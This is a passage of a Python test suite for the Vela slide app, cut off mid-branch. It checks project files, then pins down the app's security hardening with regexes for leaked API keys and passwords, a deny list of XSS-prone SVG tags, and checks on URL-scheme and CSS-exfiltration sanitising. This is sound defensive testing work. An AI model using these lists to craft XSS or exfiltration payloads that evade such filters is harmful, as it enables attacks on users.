#!/usr/bin/env python3
"""
Vela Test Suite — runs unit + integration tests.

Usage:
  python3 tests/test_vela.py              # run unit + integration
  python3 tests/test_vela.py --unit       # unit only
  python3 tests/test_vela.py --integration # integration only
  python3 tests/test_vela.py --all        # everything: unit + integration + server + e2e + concat sync

Exit code 0 = all pass, 1 = failures.
"""

import sys, os, json, re, subprocess, tempfile, shutil, copy, time, runpy

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SKILL_DIR = os.path.join(REPO_ROOT, "skills", "vela-slides")
TEMPLATE = os.path.join(SKILL_DIR, "app", "vela.jsx")
SCRIPTS = os.path.join(SKILL_DIR, "scripts")           # lean shipped scripts: vela.py, validate.py, assemble.py
EXAMPLES = os.path.join(REPO_ROOT, "examples")
# Dev/CI toolchain lives outside the shipped skill (see tools/vela-dev/).
DEV_DIR = os.path.join(REPO_ROOT, "tools", "vela-dev")
DEV_SCRIPTS = os.path.join(DEV_DIR, "scripts")         # concat.py, serve.py, sync-skill-docs.py, *.js …
PARTS_DIR = os.path.join(REPO_ROOT, "src", "parts")    # app source part-files (first-class)
LOCAL_HTML = os.path.join(DEV_DIR, "local.html")       # dev preview shell (served by serve.py)

sys.path.insert(0, DEV_SCRIPTS)
from parts_manifest import load_part_order              # src/parts/MANIFEST.txt (single source of truth)

passes = 0
fails = 0
skips = 0

def ok(name):
    global passes
    passes += 1
    print(f"  ✅ {name}")

def fail(name, reason=""):
    global fails
    fails += 1
    print(f"  ❌ {name}{f' — {reason}' if reason else ''}")

def skip(name, reason=""):
    global skips
    skips += 1
    print(f"  ⏭️  {name}{f' — {reason}' if reason else ''}")


# ━━━ Node-suite prefetch (unit-gate wall time) ━━━━━━━━━━━━━━━━━━━━━
# The unit gate runs ~25 independent `node tests/*.cjs` suites. Each one only
# reads repo files and writes nothing that another test reads, so --unit starts
# them in a small thread pool at the beginning, and each call site collects the
# result of its own EXACT command (argv + env + kwargs). A command that was not
# prefetched, or whose arguments differ, runs synchronously as before, so a
# drift between this list and the call sites only costs time: it can never skip
# a suite or change an assertion. Each prefetched result is used once.
from concurrent.futures import ThreadPoolExecutor
_PREFETCH = {}
_PREFETCH_POOL = None

def _prefetch_key(argv, kwargs):
    env = kwargs.get("env")
    rest = tuple(sorted((k, v) for k, v in kwargs.items() if k != "env"))
    return (tuple(argv), tuple(sorted(env.items())) if env is not None else None, rest)

def prefetch_run(argv, **kwargs):
    global _PREFETCH_POOL
    if _PREFETCH_POOL is None:
        _PREFETCH_POOL = ThreadPoolExecutor(max_workers=max(2, min(4, os.cpu_count() or 2)))
    key = _prefetch_key(argv, kwargs)
    if key not in _PREFETCH:
        _PREFETCH[key] = _PREFETCH_POOL.submit(subprocess.run, argv, **kwargs)

def run_prefetched(argv, **kwargs):
    """Drop-in for subprocess.run: returns the prefetched result of this exact
    command if there is one (re-raising its exception), else runs it now."""
    fut = _PREFETCH.pop(_prefetch_key(argv, kwargs), None)
    if fut is None:
        return subprocess.run(argv, **kwargs)
    return fut.result()

def jsdom_node_env():
    """Env for the jsdom suites: CI installs jsdom at the repo root; local dev
    may have it in /tmp."""
    env = os.environ.copy()
    env["NODE_PATH"] = os.pathsep.join(filter(None, [
        env.get("NODE_PATH", ""),
        os.path.join(REPO_ROOT, "node_modules"),
        "/tmp/node_modules",
    ]))
    return env

# Plain `node tests/<suite>.cjs` lifeboat suites (one per change request), run by
# test_security(). Module level so prefetch_node_suites() uses the same list.
NODE_LIFEBOAT_SUITES = [
    ("tests/test_export_robustness.cjs",  "Export robustness (CR1 str.includes)"),
    ("tests/test_modal_scroll.cjs",       "Modal scroll/overflow (CR3 release notes)"),
    ("tests/test_storage_warning.cjs",    "Artifact storage warning (CR2)"),
    ("tests/test_block_toolbar_clip.cjs", "Block toolbar clip (CR4)"),
    ("tests/test_icon_picker_escape.cjs", "Icon picker Escape (CR5)"),
    ("tests/test_deck_key_allowlist.cjs", "Deck-ingress key allowlist (drop/survive/clamp/depth)"),
    ("tests/test_deck_theme.cjs",         "Deck theme tokens + fonts (sanitize, doors, per-slide merge)"),
    ("tests/test_sanitizer_robustness.cjs", "Deck sanitizer robustness (total, linear time, typed)"),
    ("tests/test_search_rank.cjs",       "Search relevance (phrase, proximity, title, idf, query safety)"),
    ("tests/test_story_logic.cjs",        "Story images (state machine, drop filter, grid plans)"),
    ("tests/test_animated_image.cjs",     "Animated GIF/WebP/APNG kept on paste and drop (structure walk, caps)"),
    ("tests/test_narrow_layout.cjs",      "Narrow (portrait) layout rules (grid columns, flow direction, safe widths)"),
    ("tests/test_reducer.cjs",            "Reducer state transitions (62 actions + UNDO/REDO)"),
    ("tests/test_engine_tools.cjs",       "Vera engine tools + ReAct caps (G1/G3/G4)"),
    ("tests/test_block_render.cjs",       "Block renderers (27 types via renderToStaticMarkup)"),
    ("tests/test_underline.cjs",          "++underline++ inline format (strict delimiters, edit round trip)"),
    ("tests/test_markdown_export.cjs",    "Markdown export deckToMarkdown (G7)"),
    ("tests/test_fs_guard.cjs",           "Desktop fs-guard (frozen surface + root allowlist)"),
    ("tests/test_deck_io_save.cjs",       "Desktop save state machine (CR3 no-swallow/retry/verify/echo-guard)"),
    ("tests/test_nl_reconnect.cjs",       "Desktop save/file sync recovery after the native socket drops (sleep/hibernate)"),
    ("tests/test_sync_conflict.cjs",      "Desktop sync-conflict dialog (modal, text-only, fixed errors)"),
    ("tests/test_nl_window_agents.cjs",   "Desktop window title/refocus + agent probe retry (meridian CR16/CR18/CR19)"),
    ("tests/test_deck_id_stable.cjs",     "Deck open keeps lane/module ids + timestamps (meridian CR01)"),
    ("tests/test_ai_cancel_owner.cjs",    "AI-op cancel owner-token aiWork clearing (timing + Alternatives)"),
    ("tests/test_ai_slide_selection.cjs", "AI slide adder selection race (atomic SELECT + stale-deck isolation)"),
    ("tests/test_host_flags.cjs",         "Host flags are read by exact type (never a DOM object)"),
]

def node_suite_timeout(fname):
    """Time limit of one plain node suite. The render totality section of the
    block-render suite renders some thousands of blocks; on a loaded CI runner
    it needs more than the default limit. The prefetch and the run must use
    the same value, or the prefetched result is not found."""
    return 240 if fname.endswith("test_block_render.cjs") else 60

def prefetch_node_suites():
    """Start the unit gate's plain node suites now; slowest first."""
    t = lambda name: os.path.join(REPO_ROOT, "tests", name)
    plain = dict(capture_output=True, text=True, timeout=60)
    prefetch_run(["node", t("test_standalone_html.cjs")], **plain)
    prefetch_run(["node", t("test_svg_mxss.cjs")], env=jsdom_node_env(), **plain)
    prefetch_run(["node", t("test_data_image_uri.cjs")], env=jsdom_node_env(), **plain)
    for fname, _label in sorted(NODE_LIFEBOAT_SUITES, key=lambda e: e[0] not in (
            "tests/test_nl_window_agents.cjs", "tests/test_deck_io_save.cjs",
            "tests/test_underline.cjs", "tests/test_block_render.cjs")):
        prefetch_run(["node", os.path.join(REPO_ROOT, fname)], **dict(plain, timeout=node_suite_timeout(fname)))
    for name in ("test_image_preserve.cjs", "test_ux_logic.cjs", "test_css_exfil.cjs"):
        prefetch_run(["node", t(name)], **plain)


# ━━━ Unit Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_unit():
    print("\n── Unit Tests ──")

    # 1. Every part-file the manifest lists exists. The list is NOT duplicated
    #    here: src/parts/MANIFEST.txt is the single source of truth shared with
    #    concat.py and lint.py (a hardcoded copy here had silently gone stale,
    #    omitting part-pptx.jsx).
    expected_parts = load_part_order()
    missing = [p for p in expected_parts if not os.path.exists(os.path.join(PARTS_DIR, p))]
    if not missing:
        ok(f"All {len(expected_parts)} part-files present")
    else:
        fail(f"Part-files present", f"missing: {missing}")

    # 2. SKILL.md exists and has valid frontmatter
    skill_md = os.path.join(SKILL_DIR, "SKILL.md")
    if os.path.exists(skill_md):
        content = open(skill_md, encoding="utf-8").read()
        if content.startswith("---") and "name:" in content and "description:" in content:
            ok("SKILL.md has valid frontmatter")
        else:
            fail("SKILL.md frontmatter", "missing --- or name/description fields")
    else:
        fail("SKILL.md exists")

    # 3. Template has STARTUP_PATCH marker
    if os.path.exists(TEMPLATE):
        tpl = open(TEMPLATE, encoding="utf-8").read()
        if "const STARTUP_PATCH = null;" in tpl:
            ok("STARTUP_PATCH marker present in template")
        else:
            fail("STARTUP_PATCH marker", "not found in vela.jsx")
    else:
        fail("vela.jsx exists")

    # 4. Validate example deck JSON
    starter = os.path.join(EXAMPLES, "vela-demo.vela")
    if os.path.exists(starter):
        try:
            deck = json.load(open(starter, encoding="utf-8"))
            assert "lanes" in deck or "slides" in deck, "no lanes or slides key"
            assert "deckTitle" in deck, "no deckTitle"
            ok("vela-demo.vela is valid JSON with expected structure")
        except Exception as e:
            fail("vela-demo.vela valid", str(e))
    else:
        fail("vela-demo.vela exists")

    # 5. Scripts exist and are valid Python
    for script, sdir in [("concat.py", DEV_SCRIPTS), ("assemble.py", SCRIPTS), ("validate.py", SCRIPTS)]:
        path = os.path.join(sdir, script)
        if os.path.exists(path):
            result = subprocess.run(
                [sys.executable, "-c", f"import py_compile; py_compile.compile({path!r}, doraise=True)"],
                capture_output=True, text=True
            )
            if result.returncode == 0:
                ok(f"{script} compiles without errors")
            else:
                fail(f"{script} compiles", result.stderr.strip())
        else:
            fail(f"{script} exists")

    # 6. References exist
    for ref in ["block-schema.md", "design-patterns.md", "themes.md"]:
        path = os.path.join(SKILL_DIR, "references", ref)
        if os.path.exists(path) and os.path.getsize(path) > 100:
            ok(f"references/{ref} present and non-empty")
        else:
            fail(f"references/{ref}")


# ━━━ Security Tests ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

def test_security():
    print("\n── Security Tests ──")

    all_jsx = ""
    for root, dirs, files in os.walk(os.path.join(SKILL_DIR, "app")):
        for f in files:
            if f.endswith(".jsx"):
                all_jsx += open(os.path.join(root, f), encoding="utf-8").read()

    # 1. No API keys or secrets
    secret_patterns = [
        (r'sk-ant-[a-zA-Z0-9]', "Anthropic API key"),
        (r'sk_[a-zA-Z0-9]{20,}', "Secret key pattern"),
        (r'ANTHROPIC_API_KEY\s*=', "Hardcoded API key assignment"),
        (r'password\s*=\s*["\'][^"\']+["\']', "Hardcoded password"),
    ]
    for pattern, desc in secret_patterns:
        if re.search(pattern, all_jsx):
            fail(f"No {desc} in code")
        else:
            ok(f"No {desc} in code")

    # 2. No personal emails
    email_patterns = [r'verabelusi', r'rqideb', r'@gmail\.com', r'@outlook\.com']
    found_emails = [p for p in email_patterns if re.search(p, all_jsx)]
    if not found_emails:
        ok("No personal email addresses in code")
    else:
        fail("Personal emails", f"found: {found_emails}")

    # 3. No private service URLs
    private_patterns = [r'workers\.dev', r'ngrok', r'localhost:\d+']
    found_private = [p for p in private_patterns if re.search(p, all_jsx)]
    if not found_private:
        ok("No private service URLs in code")
    else:
        fail("Private URLs", f"found: {found_private}")

    # 4. SVG sanitization present (defense-in-depth, DOM-based via sanitizeSvgMarkup)
    #    v12.54: switched from a SVG_BLOCKED_TAGS blocklist to a SVG_ALLOWED_TAGS
    #    allowlist mirroring DOMPurify's `svg + svgFilters` profile. Dangerous
    #    elements (script/foreignObject/use/animate*/iframe/embed/object/link)
    #    are removed simply because they are not in the allowlist.
    if 'SVG_ALLOWED_TAGS' in all_jsx and '!SVG_ALLOWED_TAGS.has(tag)' in all_jsx:
        ok("SVG sanitizer uses allowlist (DOMPurify-style), not blocklist")
    else:
        fail("SVG allowlist sanitizer",
             "sanitizeSvgMarkup must enforce SVG_ALLOWED_TAGS via `!SVG_ALLOWED_TAGS.has(tag)` remove")

    #    href/xlink:href scheme filtering inside the DOMParser walk.
    if 'xlink:href' in all_jsx and "startsWith(\"javascript:\")" in all_jsx:
        ok("SVG xlink:href / href scheme sanitization present")
    else:
        fail("SVG xlink:href sanitization")

    #    svg BLOCK markup must route through the DOM-based sanitizer (not the old regex chain).
    if 'sanitizeSvgMarkup(clean.markup' in all_jsx and 'processed = sanitizeSvgMarkup(processed)' in all_jsx:
        ok("svg block routes markup through sanitizeSvgMarkup (import + render)")
    else:
        fail("svg block sanitizeSvgMarkup routing", "svg block must use DOM-based sanitizer at import and render")

    #    <a href> is ALLOWLIST through the canonical link gate (sanitizeUrl), plus a
    #    same-document fragment. Blocklist alone would let file:/blob:/chrome:/intent:
    #    through after browser normalization. (Behaviour: tests/test_svg_mxss.cjs.)
    if 'const safe = sanitizeUrl(a.value);' in all_jsx and 'if (!safe) { drop(); continue; }' in all_jsx:
        ok("SVG href validation uses scheme allowlist (post-DOMParser)")
    else:
        fail("SVG href allowlist", "href scheme check must use an allowlist, not a blocklist")

    # 5. sanitizeString strips HTML tags
    if 'replace(/<[^>]*>/g' in all_jsx:
        ok("sanitizeString strips HTML tags")
    else:
        fail("sanitizeString HTML stripping")

    # 6. sanitizeString strips NULL bytes (studyNotes X-Ray sentinel safety)
    if 'replace(/\\u0000/g' in all_jsx:
        ok("sanitizeString strips NULL bytes (sentinel safety)")
    else:
        fail("sanitizeString NULL byte stripping", "required for parseInline link sentinel safety")

    # 6b. sanitizeString hardened against incomplete single-pass tag stripping:
    #     strip /<[^>]*>/ to a fixpoint, then drop each residual tag-opening run of "<"
    #     (CodeQL js/incomplete-multi-character-sanitization). Since v13.96 the
    #     fixpoint is one linear pass over the part up to the last ">" (the
    #     behaviour is pinned by tests/test_sanitizer_robustness.cjs against the
    #     previous loop); the loop form must not come back (quadratic time).
    if 'out.lastIndexOf(">")' in all_jsx and 'while (out !== prev)' not in all_jsx and 'return out.replace(/<+/g, (run, at, str) =>' in all_jsx:
        ok("sanitizeString strips tags in one linear pass + drops each residual run of '<'")
    else:
        fail("sanitizeString incomplete-sanitization hardening",
             "must loop /<[^>]*>/ to a fixpoint and strip residual tag-opening '<'")

    # 6c. PDF export link extraction allowlists URL schemes via sanitizeUrl, so a
    #     javascript:/data:/vbscript: href can never become a live PDF annotation
    #     (CodeQL js/incomplete-url-scheme-check).
    if 'href.startsWith("javascript:")' not in all_jsx \
            and 'sanitizeUrl(el.getAttribute("data-pdf-link"))' in all_jsx:
        ok("PDF extractLinks routes hrefs through sanitizeUrl allowlist")
    else:
        fail("PDF link scheme allowlist",
             "extractLinks must sanitize hrefs via sanitizeUrl (drop javascript:/data:/vbscript:)")

    # 6d. sanitizeUrl validates-and-emits one canonical form: it must reject raw
    #     backslashes and return the parser serialization for http(s) rather than
    #     the raw input, so a schemeless authority ref that parses as http(s)
    #     cannot survive verbatim into an export hyperlink target
    #     (CodeQL js/incomplete-url-scheme-check — parse-vs-emit differential).
    if 'if (trimmed.includes("\\\\")) return "";' in all_jsx \
            and 'return parsed.href;' in all_jsx:
        ok("sanitizeUrl rejects backslashes and emits canonical http(s) form")
    else:
        fail("sanitizeUrl parse-vs-emit hardening",
             "must reject raw backslashes and return parsed.href for http(s), not the raw input")

    # 6e. PowerPoint export re-validates each hyperlink target through sanitizeUrl
    #     at the point it becomes an External relationship (defense-in-depth: an
    #     External rel target is a higher-trust sink than a browser link).
    if 'const safeHref = sanitizeUrl(l.href);' in all_jsx \
            and 'target: safeHref' in all_jsx:
        ok("pptx export re-validates hyperlink targets at the external-rel boundary")
    else:
        fail("pptx hyperlink re-validation",
             "buildPptx must re-sanitizeUrl each link before emitting a TargetMode=External rel")

    # 6f. Every PDF hyperlink target is written through the single audited PDF-string
    #     encoder (pdfStringEncode), never interpolated raw into the "(...)" literal.
    #     A raw "(${...})" URI write is a PDF literal-string injection sink (a deck
    #     link could close the string early and inject PDF action syntax).
    if '/URI (${link.url})' not in all_jsx \
            and '/URI ${pdfStringEncode(link.url)}' in all_jsx \
            and '/URI ${pdfStringEncode(link.href)}' in all_jsx:
        ok("PDF URI actions encode targets via pdfStringEncode (both raster + vector)")
    else:
        fail("PDF URI literal-string encoding",
             "raster and vector PDF URI writes must use pdfStringEncode(link.url/href), not raw (${...})")
    # 6g. Raster PDF link collection re-validates the scheme at the sink boundary.
    if 'const url = sanitizeUrl(el.getAttribute("data-pdf-link"));' in all_jsx:
        ok("collectSlideLinks re-validates data-pdf-link scheme via sanitizeUrl")
    else:
        fail("raster PDF link scheme re-validation",
             "collectSlideLinks must sanitizeUrl the data-pdf-link before it becomes a PDF action")

    # 7. sanitizeStudyNotes exists and routes diagram through sanitizeSvgMarkup
    if 'function sanitizeStudyNotes' in all_jsx:
        ok("sanitizeStudyNotes helper present")
    else:
        fail("sanitizeStudyNotes helper missing")
    if 'sanitizeStudyNotes' in all_jsx and 'sanitizeSvgMarkup(raw.diagram' in all_jsx:
        ok("sanitizeStudyNotes routes diagram through sanitizeSvgMarkup")
    else:
        fail("sanitizeStudyNotes diagram sanitization")
    if 'sanitizeStudyNotes' in all_jsx and 'sanitizeUrl(v.url' in all_jsx:
        ok("sanitizeStudyNotes glossary URL sanitization")
    else:
        fail("sanitizeStudyNotes glossary URL sanitization")

    # 8. SVG_ALLOWED_TAGS allowlist must EXCLUDE the historically-dangerous set
    #    (the inverse of the old blocklist coverage check). If any of these
    #    ever creeps back into the allowlist, that's a regression.
    forbidden_in_allowlist = [
        "script", "foreignobject", "iframe", "embed", "object", "link",
        "use",                   # cross-doc reference XSS (Cure53 #283 class)
        "animate", "animatetransform", "animatemotion", "animatecolor",
        "set", "mpath", "discard", "cursor",  # SMIL attr-mutation family
        "handler", "listener",   # legacy scripting hooks
        # HTML rawtext-on-serialize family (HTML 13.3 step 3.2): even if a future
        # browser routed these through SVG namespace, text-node escaping rules
        # differ — keep them out of the allowlist entirely.
        "xmp", "noembed", "noframes", "noscript", "plaintext", "listing",
    ]
    allow = re.search(r'SVG_ALLOWED_TAGS = new Set\(\[([\s\S]*?)\]\)', all_jsx)
    allow_lower = (allow.group(1).lower() if allow else "")
    leaked = [t for t in forbidden_in_allowlist if f'"{t}"' in allow_lower]
    if allow and not leaked:
        ok("SVG_ALLOWED_TAGS excludes script/foreignObject/use/animate*/iframe/embed/object/link + rawtext family")
    else:
        fail("SVG_ALLOWED_TAGS coverage",
             f"dangerous tags present in allowlist: {leaked or 'allowlist not found'}")

    #    Allowlist must include the legitimate Mermaid/draw.io/Vera diagram surface
    #    (structural + shapes + filter primitives) so existing decks render.
    required_in_allowlist = [
        "svg", "g", "defs", "title", "desc", "marker", "clippath", "mask", "pattern",
        "circle", "ellipse", "line", "path", "polygon", "polyline", "rect",
        "text", "tspan", "lineargradient", "radialgradient", "stop",
        "fegaussianblur", "fecolormatrix", "feblend", "feoffset", "femerge",
    ]
    missing_allow = [t for t in required_in_allowlist if f'"{t}"' not in allow_lower]
    if allow and not missing_allow:
        ok("SVG_ALLOWED_TAGS includes structural + shape + text + filter primitives")
    else:
        fail("SVG_ALLOWED_TAGS coverage", f"missing legitimate elements: {missing_allow}")

    # 8b. SVG <style> ELEMENT is NOT allowed. An inline <style> injected via
    #     dangerouslySetInnerHTML applies DOCUMENT-GLOBAL CSS (not scoped to the SVG),
    #     so deck selectors could restyle/hide/relocate/re-label the trusted app UI
    #     (UI-redress / clickjacking of real controls). The element is dropped outright
    #     by the allowlist; isSvgStyleSafe is retained ONLY for the element-local
    #     inline style="" attribute + url-ref presentation attrs (exfil beacon guard).
    if '"style"' not in allow_lower and 'function isSvgStyleSafe' in all_jsx:
        ok("SVG <style> element excluded from SVG_ALLOWED_TAGS (no document-global CSS injection)")
    else:
        fail("SVG <style> element must be disallowed",
             "'style' must NOT be in SVG_ALLOWED_TAGS — a <style> element is document-global CSS "
             "(UI-redress/clickjack); isSvgStyleSafe must remain for inline style/url-ref attrs")

    # 9. sanitizeSvgMarkup strips comment/CDATA/PI nodes — mXSS fix (v12.45)
    if 'child.nodeType !== 1 && child.nodeType !== 3' in all_jsx:
        ok("sanitizeSvgMarkup drops comment/CDATA/PI nodes (mXSS)")
    else:
        fail("sanitizeSvgMarkup CDATA/comment node strip", "mutation-XSS regression risk")

    # 9a. SECURITY (UI-integrity): there must be NO code path that re-admits a
    # <style> element. A <style> injected via dangerouslySetInnerHTML is
    # document-global CSS — deck selectors could restyle/relocate/re-label the
    # trusted app UI and clickjack a real destructive control. The element is
    # dropped by the SVG_ALLOWED_TAGS check; assert no `tag === "style"`
    # retention branch has crept back in (recurrence guard).
    if not re.search(r'tag\s*===\s*"style"', all_jsx):
        ok("sanitizeSvgMarkup has no <style>-retention branch (element dropped by allowlist)")
    else:
        fail("SVG <style> retention branch must not exist",
             'a `tag === "style"` branch re-admits document-global CSS (UI-redress/clickjack); '
             "<style> must be dropped by the SVG_ALLOWED_TAGS allowlist, not filtered")

    # 9b. v12.54: isSvgStyleSafe rejects '<' and ']]>' as defense-in-depth.
    if re.search(r'isSvgStyleSafe[\s\S]*?css\.indexOf\("<"\)\s*!==\s*-1\s*\)\s*return\s+false', all_jsx) and \
       re.search(r'isSvgStyleSafe[\s\S]*?css\.indexOf\("\]\]>"\)\s*!==\s*-1\s*\)\s*return\s+false', all_jsx):
        ok("isSvgStyleSafe rejects '<' and ']]>' (defense-in-depth for rawtext breakout)")
    else:
        fail("isSvgStyleSafe rawtext-breakout filters",
             "must reject '<' and ']]>' so a CDATA/comment slip can't re-enable mXSS")

    # 9b-2. v12.59: close the SVG auto-load exfil class (Vela decks load NOTHING
    # external). Four structural guards — behaviour is gated functionally by the
    # jsdom round-trip (9c), these source checks document & pin the mechanism.
    # (1) isSvgStyleSafe rejects non-url() functions fed a string literal
    #     (image-set/image/cross-fade/src string sources — the residual bypass).
    #     Checked on the code statement inside the function body (comment lines
    #     are removed first), so leftover text in a comment cannot pass it.
    _svg_fn = re.search(r"\nfunction isSvgStyleSafe\(css\) \{\n([\s\S]*?)\n\}\n", all_jsx)
    _svg_code = "\n".join(l for l in (_svg_fn.group(1) if _svg_fn else "").split("\n") if not l.lstrip().startswith("//"))
    if 'if (fnCalls.some((f) => f.quoted && f.name.toLowerCase() !== "url")) return false;' in _svg_code:
        ok("isSvgStyleSafe rejects string-source CSS functions (image-set/image/cross-fade/src)")
    else:
        fail("isSvgStyleSafe string-source function reject",
             "must reject any non-url() CSS function fed a quoted string (image-set bypass)")
    # (2) presentation/style attributes routed through the same filter, with the
    #     style="" DECLARATION LIST taking the stricter property-allowlist gate
    #     (isSvgInlineStyleSafe) on top of it. Behavior is executed by
    #     test_svg_mxss.cjs / test_css_exfil.cjs; this only pins the wiring.
    if 'SVG_URL_REF_ATTRS' in all_jsx and 'urlRefAttr && !cssOk(a.value)' in all_jsx \
       and 'SVG_URL_REF_ATTRS.has(name) || CSS_PAINT_KEY.test(cssKeyStem(name))' in all_jsx \
       and 'name === "style" ? (v) => isSvgInlineStyleSafe(v, tag) : isSvgStyleSafe' in all_jsx \
       and 'SVG_ROOT_BLOCKED' in all_jsx:
        ok("SVG presentation/style attrs filtered via SVG_URL_REF_ATTRS (style= takes the property allowlist)")
    else:
        fail("SVG presentation-attr URL filter",
             "fill/filter/mask/marker/clip-path/cursor values must pass isSvgStyleSafe; style= must pass isSvgInlineStyleSafe")
    # (3) non-anchor href/xlink:href is #fragment-only; <a> keeps the scheme allowlist.
    if 'if (ref.startsWith("#")) {' in all_jsx and '} else if (tag === "a" && !xlink) {' in all_jsx:
        ok("SVG href policy split: <a> click-nav allowlist vs #fragment-only auto-load refs")
    else:
        fail("SVG non-anchor href fragment-only",
             "feImage/image/use href must be #fragment-only; only <a> may carry http/https")
    # (4) image-block src restricted to inline data:image/* (no network).
    if re.search(r'sanitizeUrl\(clean\.src,\s*\["data:"\]\)', all_jsx) and 'data:image/' in all_jsx:
        ok("image-block src restricted to inline data:image/* (no network)")
    else:
        fail("image-block src data:image-only",
             "image src must be inline data:image/* — http/https auto-load beacon otherwise")
    # (5) v12.62: SVG sanitizer strips src/srcset (inert in SVG, but <image>
    #     HTML-aliases to a fetching <img> when the output is re-parsed as HTML)
    #     AND keeps the output SVG-scoped so HTML-aliasing can't occur at the sink.
    #     Behaviour is gated functionally by the jsdom round-trip (9c).
    if re.search(r'name === "src" \|\| name === "srcset"', all_jsx):
        ok("SVG sanitizer strips src/srcset (HTML-alias <image>->fetching <img> beacon)")
    else:
        fail("SVG src/srcset strip",
             "src/srcset must be stripped — bare <image src> HTML-aliases to a zero-click <img> fetch")
    if 'top[0].localName' in all_jsx and 'top[0].outerHTML' in all_jsx and 'root.outerHTML' in all_jsx:
        ok("SVG sanitizer output kept SVG-scoped (no HTML-insertion-mode re-parse at the sink)")
    else:
        fail("SVG output SVG-scoping",
             "sanitizeSvgMarkup must return an SVG-scoped string so <image> etc. cannot HTML-alias at the dangerouslySetInnerHTML sink")

    # 9c. v12.54: CI-gated functional round-trip via jsdom — the source-only
    # checks above gave false confidence in v12.53 because the right code
    # was present but unreachable inside <style>. This script actually
    # runs the sanitizer and asserts no live handler materializes.
    mxss_script = os.path.join(REPO_ROOT, "tests", "test_svg_mxss.cjs")
    if os.path.exists(mxss_script):
        env = jsdom_node_env()
        try:
            r = run_prefetched(
                ["node", mxss_script],
                capture_output=True, text=True, timeout=60, env=env,
            )
            if r.returncode == 0:
                # Last summary line: "  N passed, 0 failed"
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                count = m.group(1) if m else "?"
                ok(f"SVG mXSS jsdom round-trip suite ({count} payloads)")
            elif r.returncode == 2:
                skip("SVG mXSS jsdom round-trip suite", "jsdom not installed — run: npm install")
            else:
                fail("SVG mXSS jsdom round-trip suite",
                     f"node tests/test_svg_mxss.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("SVG mXSS jsdom round-trip suite", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("SVG mXSS jsdom round-trip suite", "timeout after 60s")
    else:
        fail("SVG mXSS jsdom round-trip suite", f"missing: {mxss_script}")

    # 9b. Inline data: image sanitization — sanitizeImageDataUri (v12.63).
    # data:image/svg+xml is live SVG reaching <img src>; this asserts it is
    # routed through sanitizeSvgMarkup and non-image data: types are dropped.
    dimg_script = os.path.join(REPO_ROOT, "tests", "test_data_image_uri.cjs")
    if os.path.exists(dimg_script):
        env = jsdom_node_env()
        try:
            r = run_prefetched(
                ["node", dimg_script],
                capture_output=True, text=True, timeout=60, env=env,
            )
            if r.returncode == 0:
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                count = m.group(1) if m else "?"
                ok(f"data: image sanitization suite ({count} cases)")
            elif r.returncode == 2:
                skip("data: image sanitization suite", "jsdom not installed — run: npm install")
            else:
                fail("data: image sanitization suite",
                     f"node tests/test_data_image_uri.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("data: image sanitization suite", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("data: image sanitization suite", "timeout after 60s")
    else:
        fail("data: image sanitization suite", f"missing: {dimg_script}")

    # 9c. AI image preservation (CR: edits must never drop existing images).
    # preserveImages / restoreImageSrcs re-attach real srcs and re-append any
    # image the model omitted, so image blocks survive every edit path.
    imgpres_script = os.path.join(REPO_ROOT, "tests", "test_image_preserve.cjs")
    if os.path.exists(imgpres_script):
        try:
            r = run_prefetched(["node", imgpres_script], capture_output=True, text=True, timeout=60)
            if r.returncode == 0:
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                count = m.group(1) if m else "?"
                ok(f"AI image preservation suite ({count} cases)")
            else:
                fail("AI image preservation suite",
                     f"node tests/test_image_preserve.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("AI image preservation suite", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("AI image preservation suite", "timeout after 60s")
    else:
        fail("AI image preservation suite", f"missing: {imgpres_script}")

    # 9d. Sprint 7-1 UX logic: minutes formatting, slide-visibility helpers,
    # blank-slide derivation, and the new reducer actions.
    uxlogic_script = os.path.join(REPO_ROOT, "tests", "test_ux_logic.cjs")
    if os.path.exists(uxlogic_script):
        try:
            r = run_prefetched(["node", uxlogic_script], capture_output=True, text=True, timeout=60)
            if r.returncode == 0:
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                count = m.group(1) if m else "?"
                ok(f"Sprint 7-1 UX logic suite ({count} cases)")
            else:
                fail("Sprint 7-1 UX logic suite",
                     f"node tests/test_ux_logic.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("Sprint 7-1 UX logic suite", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("Sprint 7-1 UX logic suite", "timeout after 60s")
    else:
        fail("Sprint 7-1 UX logic suite", f"missing: {uxlogic_script}")

    # 9d2. Standalone HTML export machinery (buildStandaloneHtml et al., part-pdf.jsx):
    # splices the current deck into the app's own JSX, transpiles with the vendored
    # Babel, and neutralizes </script>/<!-- in the COMPILED output before inlining
    # alongside 3 CDN <script> tags pinned by SRI. Drives the REAL functions (regex-
    # extracted from part-pdf.jsx) against the real vela.jsx + demo deck.
    standalone_script = os.path.join(REPO_ROOT, "tests", "test_standalone_html.cjs")
    if os.path.exists(standalone_script):
        try:
            r = run_prefetched(["node", standalone_script], capture_output=True, text=True, timeout=60)
            if r.returncode == 0:
                m = re.search(r'(\d+)\s+passed,\s+(\d+)\s+failed', r.stdout)
                count = m.group(1) if m else "?"
                ok(f"Standalone HTML export machinery suite ({count} checks)")
            elif r.returncode == 2:
                skip("Standalone HTML export machinery suite", "missing vela.jsx/vendor babel — run concat.py")
            else:
                fail("Standalone HTML export machinery suite",
                     f"node tests/test_standalone_html.cjs exited {r.returncode}\n{r.stdout}\n{r.stderr}")
        except FileNotFoundError:
            fail("Standalone HTML export machinery suite", "node not on PATH")
        except subprocess.TimeoutExpired:
            fail("Standalone HTML export machinery suite", "timeout after 60s")
    else:
